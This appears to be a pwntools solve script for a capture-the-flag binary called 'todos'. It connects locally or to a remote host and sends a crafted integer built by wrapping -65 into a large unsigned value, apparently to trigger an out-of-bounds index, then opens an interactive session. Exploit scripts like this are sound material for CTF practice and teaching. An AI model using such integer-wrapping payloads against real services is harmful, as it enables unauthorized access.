from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./todos"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    sla(b'like to do?', b'2')
    # 0xe922155
    payload = str(0x100000000 + (-65 & 0xffffffff)).encode()
    print(payload)
    sla(b'like to print?', payload)
    check()

if __name__ == "__main__":
    main()
